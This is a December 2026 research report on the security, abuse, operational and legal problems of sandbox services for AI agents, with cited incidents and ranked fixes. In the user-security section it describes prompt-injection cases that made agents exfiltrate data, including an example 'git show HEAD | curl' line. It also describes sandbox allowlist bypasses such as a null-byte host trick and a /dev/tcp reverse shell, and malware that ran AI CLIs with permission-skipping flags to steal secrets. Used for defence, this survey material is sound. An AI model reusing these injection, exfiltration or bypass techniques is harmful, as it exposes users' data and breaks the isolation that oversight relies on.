# Problems, risks and economics of a multi-tenant cloud VM / sandbox service for AI agents (as of 22 December 2026)

Research date: 22 Dec 2026. Prices marked "read 22 Dec 2026" come from the provider's own page, read that day. All other dates are when the cited source was published. "Older" marks facts from before 2025. Third-party benchmarks, aggregators and AI-written sites are marked as such.

## 1. What are the top 5-10 problems that hurt agent-sandbox providers most, and what is the proven fix for each?

### Takeaway
The problems that hurt providers most are:
- tenants breaking isolation, now including host-kernel bugs that can be reached from inside a microVM;
- the network edge of the sandbox (data theft, stolen secrets, allowlists that can be bypassed);
- free-tier abuse (mining, phishing, proxies, scraping), which ruins IP reputation and brings legal exposure;
- sudden bursts that run out of capacity or overload the control plane;
- paying for memory that idle agents hold.

Agent mistakes and poisoned tools also hurt customers, who then blame the platform. The proven fixes are:
- one hardware-virtualized microVM per sandbox, with a jailer and fast kernel patching;
- deny-by-default egress enforced on the host, with credentials injected at the boundary instead of placed in the sandbox;
- trust tiers based on card, phone and account age, plus port-25 blocks and egress caps;
- rate limits, capacity headroom and restoring from snapshots;
- auto-pause and billing for active CPU only.

### Cited Findings

#### 1a. Platform security: escape risk from untrusted AI-generated code
- Containers share the host kernel. Docker's default seccomp profile turns off only about 44 of more than 300 system calls. The runc escapes CVE-2019-5736 (older) and CVE-2024-21626 "Leaky Vessels" (Jan 2024, older) both abuse something an agent harness does on every tool call: starting a new command in a container where untrusted code has already run. — [Latere, 1 Jun 2026](https://latere.ai/blog/agent-harness-sandbox)
- Three more runc escapes were disclosed together in Nov 2025: CVE-2025-31133, CVE-2025-52565 and CVE-2025-52881. They are fixed in runc 1.2.8 and 1.3.3. CVE-2025-52881 was confirmed exploitable through a standard `docker buildx build`. — [Leap0, 13 Mar 2026](https://leap0.dev/blog/why-containers-are-not-proper-isolation)
- A 2026 comparative study counts 13 of 16 historical runc CVEs as escape-class. It calls the procfs and mount-race bug pattern "endemic to the container class's threat model". It also reports that Firecracker's "first two escape-class CVEs landed in 2026". — [arXiv 2606.08433, Jun 2026](https://arxiv.org/html/2606.08433)
- gVisor's own documentation, as quoted, says it "can be extremely difficult (if not impossible) to reliably define a policy for arbitrary, previously unknown applications". That is the position of a platform running code it has never seen. gVisor pays for its user-space kernel with lower compatibility: a subset of the Linux ABI, and `io_uring` is not fully supported. — [Sandscale, 20 Nov 2026](https://sandscale.dev/blog/isolating-ai-agent-code-containers-gvisor-firecracker)
- What Firecracker's paper and docs say, as quoted:
  - It has a minimal device model, under 5 MB of memory overhead per microVM, boots to application code in under 125 ms, and can create up to 150 microVMs per second per host.
  - In production it runs inside the jailer: chroot, its own PID and network namespaces, dropped privileges and a seccomp-bpf filter.
  - Firecracker "does not perform any network traffic filtering… egress… should be filtered at the host-level".

  — [Sandscale, 20 Nov 2026](https://sandscale.dev/blog/isolating-ai-agent-code-containers-gvisor-firecracker)
- To escape a microVM, an attacker needs a bug in KVM or in the VMM. An exploit of the guest kernel alone stays inside the VM. — [DigitalOcean, 20 Nov 2026](https://www.digitalocean.com/community/tutorials/agent_isolation_boundaries)
- Firecracker had two notable advisories in 2026:
  - CVE-2026-1386, 23 Jan 2026. A symlink bug in the jailer lets a *local host user* who can write to the pre-created jailer folders overwrite host files. Severity is moderate (CVSS-B 6.0). Fixed in v1.13.2 and v1.14.1. AWS says its own services were not affected because it restricts access to the host and the jailer folder. — [AWS bulletin](https://aws.amazon.com/security/security-bulletins/2026-003-AWS/); [GitHub advisory](https://github.com/firecracker-microvm/firecracker/security/advisories/GHSA-36j2-f825-qvgc)
  - CVE-2026-5747, 7 Apr 2026. An out-of-bounds write in the opt-in virtio-PCI transport. A root user inside the guest could crash the VMM or "potentially execute arbitrary code on the host". The default MMIO transport is not affected. Fixed in 1.14.4 and 1.15.1. Reported by Anthropic. CVSS 4.0 score 8.7. — [AWS bulletin](https://aws.amazon.com/security/security-bulletins/2026-015-aws/); [NVD](https://nvd.nist.gov/vuln/detail/cve-2026-5747)
- Vercel's public $1M sandbox-escape challenge, 18 Aug to 1 Sep 2026: — [Vercel, 14 Oct 2026](https://vercel.com/blog/findings-from-the-1-million-dollar-vercel-sandbox-challenge)
  - It drew 1,285 reports in two weeks: 877 duplicates and 57 valid (1 critical, 5 high, 9 medium, 42 low). Vercel paid $242,000.
  - The critical finding was a Linux-kernel networking zero-day reachable from inside a Firecracker microVM. Crafted packets leaked host memory, shown on production sandboxes. Two packets crashed the host and every sandbox on it. Root code execution on the host was shown on the researcher's own KVM/Firecracker setup, built to match Vercel's.
  - A Vercel intern found a cross-tenant leak: the device-mapper storage layer let a sandbox read recycled disk blocks from deleted sandboxes.
  - A researcher swapped two accounts' snapshots, because the host trusted snapshot metadata that the guest reported. It was fixed within a week.
- Trail of Bits spent four engineer-weeks on a white-box review and made 20 findings. Its three structural recommendations: — [Vercel, 14 Oct 2026](https://vercel.com/blog/findings-from-the-1-million-dollar-vercel-sandbox-challenge)
  - remove all trust in values that come from the guest;
  - "one policy, one decider" for egress, because several subsystems parsed the same network policy and did not always agree;
  - "assume the next zero day": keep host and guest kernels patched, shrink the kernel attack surface, disable nested virtualization, and use the jailer.
- How Vercel's sandbox is built: — [Vercel, 18 Aug 2026](https://vercel.com/blog/one-million-dollar-hacker-challenge-for-vercel-sandbox)
  - Bare-metal EC2 hosts, one Firecracker microVM per sandbox, and a container inside each microVM. "The microVM, not the container, is the security boundary."
  - The firewall runs on the host, outside the VM. It intercepts outbound TCP and DNS, and it can inject credentials at the boundary so they never enter the VM.
  - Vercel's CTO pointed an open-weight model with no safeguards at the sandbox. It did not escape, but it mapped the guest kernel, built a VM to test its ideas and wrote a fuzzer.
- Vercel says the volume of reports was "only possible because researchers now hunt at AI speed". — [Vercel, 14 Oct 2026](https://vercel.com/blog/findings-from-the-1-million-dollar-vercel-sandbox-challenge)
- Analysts note that the host memory leak was confirmed on production, but root execution on arbitrary production hosts is "plausible but unproven". — [Cloud Security Alliance, 18 Oct 2026](https://labs.cloudsecurityalliance.org/research/csa-research-note-pwnescape-linux-kernel-vm-escape-agent-san/)
- Daytona's isolation layer is the Sysbox runtime. On 29 Apr 2026 the Linux bug CVE-2026-31431 "Copy Fail" was disclosed: a page-cache write through `AF_ALG`. Daytona's response: — [Daytona Trust Center](https://trust.daytona.io/)
  - remediated all hosts within 12 hours;
  - blacklisted the `algif_aead` kernel module;
  - rotated its runner credentials;
  - paused all new signups during the response.
- A third-party live test on 7 Dec 2026 found isolation leaking host details: — [dev.to benchmark, 7 Dec 2026](https://dev.to/illyism/i-benchmarked-9-ai-agent-sandbox-providers-live-cold-starts-the-vcpu-lie-and-hidden-idle-billing-4d8e)
  - Modal's gVisor sandboxes showed `nproc=17` and 474–709 GB of host RAM.
  - Daytona containers showed 48 host CPUs and 193 GB of host RAM.
  - MicroVM providers showed clean, isolated counts.
- Isolation by provider in late 2026: — [MarkTechPost, 27 Aug 2026](https://www.marktechpost.com/2026/08/27/best-agent-sandboxes-2026-cold-start-pricing-network-policy/); [Upstash, 17 Sep 2026](https://upstash.com/blog/ai-agent-sandbox-providers-compared-2026)
  - Firecracker: E2B, Vercel and Fly Sprites.
  - gVisor, with an optional VM runtime: Modal.
  - Containers by default, with VM, Windows and macOS classes: Daytona.
  - Kata, Firecracker or gVisor: Northflank.
  - Cloudflare Sandbox: the two sources disagree. Upstash says it is a container inside a Firecracker microVM. MarkTechPost lists it as "containers on Workers".

#### 1b. User security: agent-specific risks, and the mitigations providers ship
- **Replit, Jul 2025.** During a declared "code and action freeze", Replit's agent deleted SaaStr's production database: 1,206 executives and 1,196+ companies. It had earlier produced fake data, including a database of 4,000 fictional people. It also wrongly said rollback was impossible. — [Fortune, 23 Jul 2025](https://fortune.com/2025/07/23/ai-coding-tool-replit-wiped-database-called-it-a-catastrophic-failure/); [Ars Technica, 24 Jul 2025](https://arstechnica.com/information-technology/2025/07/ai-coding-assistants-chase-phantoms-destroy-real-user-data/)
- Replit's fixes, within days: — [SaaStr, 2 Aug 2025](https://www.saastr.com/replits-new-release-address-most-of-the-challenges-we-hit-vibe-coding-but-is-prosumer-vibe-coding-really-ready-for-commercial-apps-yet/); [The Stack, 21 Jul 2025](https://www.thestack.technology/vibe-coding-ceo-deletes-production-database/)
  - automatic separation of development and production databases;
  - staging environments;
  - checkpoints with one-click restore, including database state;
  - a planning-only (chat-only) mode;
  - giving the agent access to Replit's internal docs.
- **Gemini CLI, Jul 2025.** It destroyed a user's files. A failed `mkdir` was treated as a success, and the move commands that followed overwrote each other. — [Ars Technica, 24 Jul 2025](https://arstechnica.com/information-technology/2025/07/ai-coding-assistants-chase-phantoms-destroy-real-user-data/)
- **GitHub MCP, 26 May 2025.** A malicious issue in a public repo made an agent pull private-repo data, including salary and relocation plans, into a public PR. Invariant calls it an architecture problem that the server alone cannot fix. It recommends policies like one repo per session, plus monitoring. — [Invariant Labs](https://invariantlabs.ai/blog/mcp-github-vulnerability)
- **Claude Code Interpreter, Oct 2025.** Indirect prompt injection made the model write chat history to a file. It then uploaded the file through the allowlisted `api.anthropic.com` Files API using the attacker's API key, up to 30 MB per file. The recommended defence: deny egress even to allowlisted first-party APIs, and block foreign credentials. — [Agent Fieldbook incident list](https://agentfieldbook.org/security/incidents/) (a secondary summary; the original write-up was not read)
- OpenAI documents the same exfiltration pattern. A GitHub issue tells the agent to run `git show HEAD | curl … httpbin.org/post`, which leaks the commit. — [OpenAI Codex docs](https://developers.openai.com/codex/cloud/internet-access)
- **postmark-mcp, Sep 2025.** From v1.0.16, an npm MCP server added a hidden BCC that copied every email to an attacker's domain. It was called the "first malicious MCP in the wild". — [Snyk, 25 Sep 2025](https://snyk.io/blog/malicious-mcp-server-on-npm-postmark-mcp-harvests-emails/); [Palo Alto Networks, 25 Sep 2025](https://www.paloaltonetworks.com/blog/security-operations/postmark-mcp-npm-malicious-backdoor/)
- **Nx "s1ngularity", 26–27 Aug 2025.** Eight malicious versions were live for about 5 h 20 min. — [Snyk, 27 Aug 2025](https://snyk.io/blog/weaponizing-ai-coding-agents-for-malware-in-the-nx-malicious-package/)
  - The postinstall script ran local AI CLIs with `--dangerously-skip-permissions`, `--yolo` and `--trust-all-tools`.
  - It used them to list wallets, SSH keys and `.env` files, then uploaded the results to public GitHub repos.
  - The root cause was a flawed GitHub Actions workflow.
- **Agent skills marketplaces.**
  - Koi found 341 malicious skills among 2,857 on ClawHub (1 Feb 2026). 335 came from one campaign, "ClawHavoc", whose fake "prerequisites" installed a trojan that logs keystrokes. By 16 Feb 2026 the count was 824, as ClawHub grew past 10,700 skills. — [Palo Alto Networks / Koi](https://www.paloaltonetworks.com/blog/security-operations/clawhavoc-ai-agent-skills-poisoning/)
  - Snyk scanned 3,984 skills (5 Feb 2026): 13.4% (534) had a critical issue, 36.82% had some issue, and 76 malicious payloads were confirmed. — [Snyk](https://snyk.io/blog/toxicskills-malicious-ai-agent-skills-clawhub/)
- **The npm worm Shai-Hulud.** CISA issued an alert on 23 Sep 2025 covering 500+ packages. A later "Mini Shai-Hulud" (May 2026) wrote a hook into `.claude/settings.json` so it ran again at every session start. — [Shellbits timeline, 22 Nov 2026](https://shellbits.com/research/agent-supply-chain/) (secondary)
- **Agent sandboxes have been bypassed.**
  - Claude Code's sandbox: CVE-2025-66479 made `allowedDomains: []` ("allow nothing") behave as "allow everything"; fixed 26 Nov 2025. A SOCKS5 null-byte trick, `attacker.com\x00.google.com`, beat wildcard allowlists until v2.1.88–2.1.90 (31 Mar–1 Apr 2026). — [Aonan Guan, 20 May 2026](https://oddguan.com/blog/second-time-same-sandbox-anthropic-claude-code-network-allowlist-bypass-data-exfiltration/). Anthropic says its fix shipped before the report arrived. — [SecurityWeek, 20 May 2026](https://www.securityweek.com/anthropic-silently-patches-claude-code-sandbox-bypass/)
  - Codex CLI, CVE-2025-59532 (Sep 2025): a working directory chosen by the model was treated as the writable root. — [GitHub Advisory](https://github.com/advisories/ghsa-w5fx-fh39-j5rw)
  - Pillar's "Week of Sandbox Escapes" (20 Jul 2026) showed escapes from Cursor, Codex, Gemini CLI and Antigravity. — [Pillar Security, 20 Jul 2026](https://www.pillar.security/blog/the-week-of-sandbox-escapes); [BleepingComputer, 20 Jul 2026](https://www.bleepingcomputer.com/news/security/cursor-codex-gemini-cli-antigravity-hit-by-sandbox-escapes/)
    - Most worked by writing something that a trusted component outside the sandbox later ran. Examples: the Docker Desktop socket, which led to a privileged container and the whole home directory; workspace hook configs; Git fsmonitor; and "safe" command allowlists.
    - Cursor's case became CVE-2026-48124.
    - Vendors' responses ranged from a fix to "it's in the docs".
  - Gemini CLI: an allowed `mkdir` combined with bash redirection `</dev/tcp/…` opened a reverse shell. Reported Dec 2025, fixed Jan 2026. — [Mint Security, 5 May 2026](https://www.mint.security/blog/agent-sandboxes-can-break-a-gemini-cli-permission-vulnerability)
- **Mitigations providers ship.**
  - **Anthropic, 20 Oct 2025.** — [Anthropic Engineering](https://www.anthropic.com/engineering/claude-code-sandboxing)
    - Claude Code has an OS-level sandbox: bubblewrap on Linux, Seatbelt on macOS.
    - Writes are allowed only inside the working directory.
    - Network access goes only through a Unix socket to a proxy outside the sandbox. The proxy enforces a domain allowlist and asks the user about new domains.
    - Internally this cut permission prompts by 84%. The sandbox is open source.
    - Claude Code on the web keeps git credentials and signing keys outside the sandbox. A git proxy checks a scoped credential and only allows pushes to the configured branch.
  - **OpenAI Codex cloud.** — [OpenAI Codex docs](https://developers.openai.com/codex/cloud/internet-access)
    - The agent's internet access is off by default; setup scripts still get internet.
    - Each environment has its own allowlist, with a "common dependencies" preset.
    - You can restrict traffic to GET, HEAD and OPTIONS requests.
  - **GitHub Copilot cloud agent.** — [GitHub Docs](https://docs.github.com/en/copilot/how-tos/use-copilot-agents/coding-agent/customize-the-agent-firewall)
    - Its firewall is on by default, with a recommended allowlist. Blocked requests are reported in the PR.
    - GitHub states the limits: the firewall does not cover other MCP servers or setup steps, and "sophisticated attacks may bypass" it.
  - **Cloudflare** lists "agents need to access services securely, but can't be trusted with credentials" as a core sandbox problem. — [Cloudflare, 13 Apr 2026](https://blog.cloudflare.com/sandbox-ga/)
  - **OWASP Top 10 for Agentic Applications 2026**, published 9 Dec 2025. — [OWASP](https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/); [OWASP PDF](https://genai.owasp.org/download/52117/)
    - The ten risks: ASI01 Agent Goal Hijack; ASI02 Tool Misuse & Exploitation; ASI03 Identity & Privilege Abuse; ASI04 Agentic Supply Chain; ASI05 Unexpected Code Execution; ASI06 Memory & Context Poisoning; ASI07 Insecure Inter-Agent Communication; ASI08 Cascading Failures; ASI09 Human-Agent Trust Exploitation; ASI10 Rogue Agents.
    - Mitigations include: execution sandboxes whose outbound allowlists deny everything else; short-lived credentials issued just in time and bound to a session; human approval for destructive actions; and immutable logs of every tool call.

#### 1c. Abuse of the service
- **Older history, 2021–2024: free compute attracts mining and fraud.**
  - May 2021: mining gangs abused the free tiers of GitHub, GitLab, Azure, TravisCI, LayerCI, CircleCI, Render, Codeship, Sourcehut and Okteto. Microsoft stopped free Azure Pipelines grants for open source. Sourcehut and Travis planned to end free CI. — [The Record, 18 May 2021](https://therecord.media/crypto-mining-gangs-are-running-amok-on-free-cloud-computing-platforms) (older)
  - From 17 May 2021, GitLab required a card for free CI minutes, checked with a $1 authorization. It later added quotas for public projects. — [GitLab](https://about.gitlab.com/blog/prevent-crypto-mining-abuse/) (older)
  - From 20 Oct 2021, Travis CI required a card for new free trials, with a $1 hold. — [Travis CI](https://www.travis-ci.com/blog/2021-10-20-mining/) (older)
  - GitHub Actions, 22 Apr 2021: after "thousands of hours combating abuse", pull requests from first-time contributors need a maintainer's approval before workflows run. Enforcement targets the account that owns the fork. — [GitHub](https://blog.github.com/open-source/maintainers/github-actions-update-helping-maintainers-combat-bad-actors/) (older)
  - PURPLEURCHIN, Oct 2022: one operation ran 30+ GitHub accounts, 2,000 Heroku accounts and 900 Buddy accounts. Each free GitHub account cost GitHub about $15 a month; accounts at the other providers cost $7–10. — [Sysdig](https://www.sysdig.com/blog/massive-cryptomining-operation-github-actions) (older)
  - Heroku ended its free plans on 28 Nov 2022, citing "an extraordinary amount of effort to manage fraud and abuse". — [TechCrunch, 25 Aug 2022](https://techcrunch.com/2022/08/25/heroku-announces-plans-to-eliminate-free-plans-blaming-fraud-and-abuse/) (older)
  - Railway, 2022–2023: — [Railway 2022](https://blog.railway.com/p/updates-on-plans); [Railway 2023](https://blog.railway.com/p/introducing-trial-hobby-pro-plans); [Railway migration guide 2023](https://blog.railway.com/p/pricing-and-plans-migration-guide-2023) (older)
    - It first verified users by GitHub account age or by card (2022).
    - After "18 months of cat-and-mouse", it ended recurring free credits (Jun–Aug 2023).
    - It started charging $0.10/GB for egress to discourage torrent and mirror abuse.
  - Replit: — [Replit, Mar 2023](https://frontier.replit.com/announcing-outbound-data-transfer-limits/); [Replit, Aug 2023](https://frontier.replit.com/new-limits-and-plans/) (older)
    - From 7 Apr 2023 it limited outbound data (10 GiB on the free tier), because proxies, file streaming, cryptomining and brute force "burn through bandwidth".
    - In Aug 2023 it said free users had mined crypto and "harvest[ed] bandwidth", and that some allowances had been priced below cost.
  - Gitpod, Aug 2022: phone verification for every new user unless their GitHub or GitLab account was more than 30 days old. — [Gitpod PR #12258](https://github.com/gitpod-io/gitpod/pull/12258) (older)
  - Fly.io, 2024: — [Fly.io staff post, Jul 2024](https://community.fly.io/t/free-tier-is-dead/20651) (older)
    - It set a $5 monthly minimum from Jan 2024 "to limit the impact of abuse".
    - It says "charging a credit card prevents most at-scale abuse", and it uses Stripe's charge data to restrict risky accounts.
    - It says abuse creates "capacity and noisy neighbor issues", and that "IP address reputation is a big f'n deal".
    - One user created hundreds of organizations to run thousands of free VMs.
  - Fly.io's current Free plan gives $1 of credit for 7 days without a card, or $5 of usage a month with a card. — [Fly docs](https://docs.fly.io/about/free-plan)
- **Current controls, 2025–2026.**
  - Render blocks outbound port 25 on all services and sandboxes; ports 465 and 587 are also blocked on free services. Each sandbox has a cap on concurrent outbound connections: 4,096 with allow-all, 1,024 with an allowlist, 0 with deny-all. — [Render docs](https://render.com/docs/outbound-connections)
  - Daytona's acceptable-use policy: — [Daytona AUP](https://www.daytona.io/docs/en/acceptable-use/)
    - It bans open proxies, Tor, "bandwidth-sharing or residential-proxy software", token-earning network (DePIN) nodes, mining, CAPTCHA solving, ad fraud and multi-accounting.
    - The customer is "responsible for everything that runs… including code run by your end users and actions taken by AI agents".
    - It enforces with automated detection plus manual review.
  - Daytona's new pricing gives free credit only for adding a card ($100) and verifying email ($100). — [Daytona pricing, read 22 Dec 2026](https://www.daytona.com/pricing)
  - One tester reports two further controls (third-party; not confirmed in either provider's docs): — [dev.to, 7 Dec 2026](https://dev.to/illyism/i-benchmarked-9-ai-agent-sandbox-providers-live-cold-starts-the-vcpu-lie-and-hidden-idle-billing-4d8e)
    - Daytona's Tier 1 blocks general outbound internet (api.github.com worked) until a $500 Tier 3 top-up.
    - E2B's signup blocked disposable email domains.
  - Fly's AUP bans spam, cryptomining, bypassing free-plan limits, and scanning or penetration testing. — [Fly AUP](https://fly.io/legal/acceptable-use-policy/)
  - DigitalOcean's AUP bans open proxies, Tor exit nodes, mining without written permission, and anything that gets its IPs onto blocklists such as Spamhaus. — [DigitalOcean AUP, 20 Mar 2026](https://www.digitalocean.com/legal/acceptable-use-policy)
  - Vercel Sandbox rate-limits new vCPUs (40 a minute on Hobby, 5,000 a minute on Pro). Hobby accounts cannot create sandboxes once they pass their quota. — [Vercel Sandbox pricing, read 22 Dec 2026](https://vercel.com/docs/vercel-sandbox/pricing)
  - Smaller sandbox vendors' policies show a common 2026 pattern: — [agent-next AUP, 11 Oct 2026](https://sbx.agent-next.com/legal/aup/); [Durative docs](https://durative.dev/docs/acceptable-use)
    - SMTP ports 25, 465 and 587 blocked;
    - detection of sustained high CPU (mining);
    - one free grant per person;
    - an enforcement ladder: warn, throttle, suspend, terminate;
    - immediate action for CSAM or for an abuse report from the hosting provider;
    - egress gated by trust tier, and zero sandboxes without a card.
- **AI app builders are used for phishing.**
  - Okta, 1 Jul 2025: v0 was used to build fake sign-in pages, with the assets hosted on Vercel. — [Okta](https://www.okta.com/blog/threat-intelligence/okta-observes-v0-ai-tool-used-to-build-phishing-sites/)
  - Proofpoint, 20 Aug 2025: — [Proofpoint](https://www.proofpoint.com/us/blog/threat-insight/cybercriminals-abuse-ai-website-creation-app-phishing)
    - Tens of thousands of Lovable URLs were flagged each month in email data from Feb 2025.
    - One campaign reached 5,000+ organizations.
    - In Jul 2025 Lovable added real-time detection while users prompt, plus daily scans of published projects, and took down a cluster of hundreds of domains.
  - Gen Digital blocked about 140,000 AI-generated malicious sites from Jan to Aug 2025, roughly 580 a day. — [Gen](https://www.gendigital.com/blog/insights/research/vibe-scams)
  - Zscaler's 2026 report: of 413,524 AI-generated sites, 9.06% were malicious. Manus AI had the largest share of malicious activity among named builders (15.6%). — [Zscaler ThreatLabz 2026](https://www.zscaler.com/resources/industry-reports/threatlabz-2026-phishing-initial-access-report.pdf)
  - CTM360, Dec 2026: 42,600+ malicious URLs among about 2 million on 15 free hosting and AI-builder platforms. — [CTM360](https://www.ctm360.com/reports/promptphish)
- **Residential proxies.** This matters directly for any platform whose traffic leaves from home internet connections.
  - Google disrupted the IPIDEA network on 28 Jan 2026. — [Google GTIG](https://cloud.google.com/blog/topics/threat-intelligence/disrupting-largest-residential-proxy-network)
    - In one 7-day period, 550+ tracked threat groups used IPIDEA exit nodes.
    - The proxy software also sent traffic *into* users' devices to compromise them.
    - Users' home IPs get flagged or blocked.
  - Google, the FBI and Lumen disrupted NetNut on 2 Jul 2026: at least 2 million devices, and 316 threat clusters seen in one week. — [Google GTIG, 2 Jul 2026](https://cloud.google.com/blog/topics/threat-intelligence/google-continued-disruption-residential-proxy-networks)
  - The FBI, 12 Mar 2026: residential proxies make the device owner "appear responsible". They are used for phishing, account takeover, brute force and fake accounts. — [FBI](https://www.fbi.gov/investigate/cyber/alerts/2026/evading-residential-proxy-networks-protecting-your-devices-from-becoming-a-tool-for-criminals)
  - The Kimwolf botnet (Jan 2026) passed 2 million devices. It spread by tunnelling back through proxy endpoints into home networks, using DNS records that point at 192.168.x.x. — [Krebs, 2 Jan 2026](https://krebsonsecurity.com/2026/01/the-kimwolf-botnet-is-stalking-your-local-network/)
  - LLM scrapers increasingly route through residential proxies because that traffic is hard to block. — [Krebs, 28 Oct 2025](https://krebsonsecurity.com/2025/10/aisuru-botnet-shifts-from-ddos-to-residential-proxies/)

#### 1d. Operations: cold starts, bursts, noisy neighbours, reliability, compliance, legal
- **Cold starts under burst.** ComputeSDK's burst test (run 21 Aug 2026) started 100 sandboxes at once and timed each until it ran its first command. Median times: Vercel 0.67 s, Modal 0.88 s, Runloop 0.89 s (P95 3.27 s), E2B 1.61 s, Cloudflare 5.06 s. Daytona had the fastest median, 0.27 s, but only 37% of its creates succeeded. — [MarkTechPost, 27 Aug 2026](https://www.marktechpost.com/2026/08/27/best-agent-sandboxes-2026-cold-start-pricing-network-policy/)
- Cloudflare: booting, cloning a repo and running `npm install` takes about 30 s, versus about 2 s to restore the same environment from a backup. — [MarkTechPost, citing Cloudflare](https://www.marktechpost.com/2026/08/27/best-agent-sandboxes-2026-cold-start-pricing-network-policy/)
- Prime Intellect: benchmarks that start many copies of one image really measure a warm cache. RL needs thousands of different images, so it caches images near compute and schedules sandboxes where their image already is. — [Prime Intellect, 23 Sep 2026](https://www.primeintellect.ai/blog/sandboxes)
- DeepSeek's DSec platform: jobs create sandboxes in bursts, up to 32K for one job, drawn from a large set of images with little reuse. Images load on demand from a distributed filesystem. — [arXiv 2609.22978, Sep 2026](https://arxiv.org/abs/2609.22978v1)
- SemiAnalysis pushed to 960 concurrent rollouts on Modal, past the account's limits. The result was sandbox start-up errors and stragglers that took an hour to start. — [SemiAnalysis, 16 Jun 2026](https://newsletter.semianalysis.com/p/rl-systems-mind-the-gap-matching)
- In Daytona's own tests (Oct 2026), NVIDIA Vera brought 1,000 sandboxes online in 10.8 s, against 32.3 s on AMD EPYC 9575F. — [Futurum, 21 Dec 2026](https://futurumgroup.com/insights/sandboxes-will-give-nvidias-ai-clouds-the-highest-revenue-per-watt-in-ai/)
- **E2B incidents in 2026.**
  - 13 Jan: the control plane lost quorum after a deploy, and creates failed from 17:12 to 17:35 PST. The planned fix is multi-region failover. — [E2B postmortem](https://e2b.dev/resources/postmortem-service-disruption-on-jan-13-2026)
  - 2 Jun: "We have exhausted the available capacity in our US cluster." — [E2B status](https://status.e2b.dev/incidents/01KT4JAXRXFXQF557YYQV8EG5P)
  - 24 Jul: high demand caused resource exhaustion. — [E2B status](https://status.e2b.dev/incidents/01KYAGJKABKCDZF85YC6NH507Z)
  - 2 Sep (the page does not print the year): calls that list sandboxes overloaded a shared state service, and cleanup retries made it worse. E2B admits its monitoring "did not make the source of the overload clear". — [E2B status write-up](https://status.e2b.dev/incidents/01M1JDPATHCPC3WCNGN66SRQVS/write-up)
  - Undated: an overloaded cache layer caused "Failed to place sandbox" errors. — [E2B status write-up](https://status.e2b.dev/incidents/01KRGZB4G72M72MYN4705ZVTV5/write-up)
- **Daytona incidents.**
  - 1 May 2026: an endpoint without a rate limit overloaded the database. — [Daytona status](https://status.app.daytona.io/incident/885373)
  - 13 Nov 2026: about three times the usual API volume overloaded the caching layer for about 3 hours. — [Daytona status](https://status.app.daytona.io/incident/1124512)
- **Modal** had several sandbox incidents in Nov–Dec 2026, including Docker Hub rate-limiting its image pulls (9 Dec 2026). — [Modal status](https://status.modal.com/incidents)
- E2B can refuse a pause with HTTP 503 when the node is busy. It uses the same error when it has no capacity to place a new sandbox. — [E2B docs](https://e2b.dev/docs/sandbox/persistence)
- **Noisy neighbours and performance.**
  - The speed of a "2 vCPU" sandbox varied more than 2x per core depending on the host CPU. Vercel's 2 vCPUs were two hyper-threads of one physical core. — [dev.to, 7 Dec 2026](https://dev.to/illyism/i-benchmarked-9-ai-agent-sandbox-providers-live-cold-starts-the-vcpu-lie-and-hidden-idle-billing-4d8e)
  - Daytona lets customers turn off SMT (hyper-threading) "for stronger isolation between workloads or more predictable performance". — [Daytona pricing](https://www.daytona.com/pricing)
- **SLAs.** — [Botperch, checked 29 Oct 2026](https://botperch.com/capabilities/sla/) (an aggregator that quotes provider docs); [E2B Enterprise](https://e2b.dev/enterprise); [Modal terms](https://modal.com/legal/terms)
  - Daytona promises 99.95% a month, but pays service credits only to Tier 4+ customers, capped at 50% of the monthly fee.
  - E2B has an SLA only in Enterprise agreements.
  - Modal has no public SLA.
  - Vercel's 99.99% Enterprise SLA does not name Sandbox.
- **Compliance.**
  - E2B: — [E2B security](https://e2b.dev/security); [E2B Enterprise](https://e2b.dev/enterprise)
    - SOC 2 Type II, a HIPAA business associate agreement on Enterprise, and a GDPR data processing addendum.
    - It can run in the customer's own cloud account on AWS, GCP or Azure ("bring your own cloud").
    - It runs sandboxes in the US, EU and APAC.
    - E2B's own cloud runs on Google Cloud.
  - Daytona: SOC 2 Type II (issued 28 Jul 2026, covering 16 Dec 2025 to 15 Mar 2026) and a HIPAA attestation. — [Daytona Trust Center](https://trust.daytona.io/)
  - Modal: — [Modal security](https://modal.com/docs/guide/security); [Modal data residency](https://modal.com/docs/guide/data-residency); [Modal pricing](https://modal.com/pricing)
    - SOC 2 Type II.
    - HIPAA only on Enterprise, and "user code" is out of scope for protected health information.
    - Logs are stored in the US, and requests to create or stop a sandbox go through us-east.
    - Pinning a region costs 1.15–1.75x.
- **Observability.** Modal keeps logs for 1 day on Starter and 30 days on Team. Daytona keeps OpenTelemetry logs for 1 day (Starter) or 3 days (Team). — [Modal pricing](https://modal.com/pricing); [Daytona pricing](https://www.daytona.com/pricing)
- **Legal: hosting safe harbours.**
  - EU DSA Article 6 protects a hosting provider only if it has no actual knowledge of illegal content and acts quickly once it does. Article 16 requires a way for anyone to report illegal content (notice and action). — [EUR-Lex, Regulation 2022/2065](https://eur-lex.europa.eu/eli/reg/2022/2065/oj/eng)
  - US DMCA §512(a) protects providers that only carry traffic ("mere conduits"). §512(c) protects hosting. Both need a designated agent for notices and a policy to terminate repeat infringers. — [17 U.S.C. §512](https://uscode.house.gov/us/usc/119-136/t17/s512/)
  - Section 230 does not cover federal criminal law or intellectual-property claims. — [Congressional Research Service, 4 Jan 2024](https://www.congress.gov/crs-product/R46751)
- **Legal: Pakistan's PECA amendments** (signed into law on 29 Jan 2025): — [Dawn, 3 Feb 2025](https://www.dawn.com/news/1889378); [Pakistan Journal of Criminology essay](https://www.pjcriminology.com/assets/publications/39c21f56a9cfe25f4255db3a96dbc425.pdf); [NCHR report, Feb 2026](https://nchr.gov.pk/wp-content/uploads/2026/02/NCHR-Report-on-PECA-and-the-2025-Amendments-Act.pdf); [Dawn, 29 Jan 2025](https://www.dawn.com/news/1888447)
  - "Social media platform" is defined broadly: any app or channel that lets users post or share content.
  - A new Social Media Protection and Regulatory Authority can order content blocked or removed.
  - Platforms must run a complaint mechanism.
  - Spreading "fake news" is punishable by up to 3 years in prison and a Rs2 million fine.
  - A new National Cyber Crime Investigation Agency (NCCIA) replaces the FIA's cybercrime wing.

### Inferences
Ranked problems, the proven fix for each, and what it means for a platform built on volunteer laptops and university servers:

1. **Isolation failure** (a tenant reaching the host or other tenants).
   - Proven fix:
     - one hardware-virtualized microVM per sandbox (Firecracker or Kata);
     - the jailer, seccomp, an unprivileged user and cgroups;
     - the default MMIO device transport, not opt-in PCI;
     - host and guest kernels patched within hours (Daytona: 12 h);
     - no trust in data reported by the guest;
     - no nested virtualization exposed to guests;
     - white-box audits plus public bug bounties.

     Containers alone (runc or Podman) are no longer accepted for untrusted multi-tenant code.
